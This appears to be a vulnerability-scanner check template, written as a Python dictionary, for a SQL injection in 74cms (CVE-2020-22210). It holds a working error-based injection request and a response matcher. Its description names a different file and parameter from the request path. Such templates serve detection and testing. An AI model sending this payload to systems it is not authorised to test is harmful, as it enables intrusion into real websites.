# -*- coding: utf-8 -*-
# POC: 74cms Sql Injection  [severity: high]
# 源文件: 74cms-sqli-8.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'CVE-2020-22210',
 'info': {'author': 'princechaddha',
          'name': '74cms Sql Injection',
          'severity': 'high',
          'tags': '74cms,sqli',
          'description': 'A SQL injection vulnerability exists in 74cms 3.2.0 via the x parameter '
                         'to ajax_officebuilding.php.',
          'reference': ['https://nvd.nist.gov/vuln/detail/CVE-2020-22210',
                        'https://github.com/blindkey/cve_like/issues/11'],
          'classification': {'cve-id': 'CVE-2020-22210'}},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/index.php?m=&c=AjaxPersonal&a=company_focus&company_id[0]=match&company_id[1][0]=test") '
                        'and extractvalue(1,concat(0x7e,md5(1234567890))) -- a'],
               'matchers': [{'type': 'word',
                             'words': ['e807f1fcf82d132f9bb018ca6738a19f'],
                             'part': 'body'}]}]}
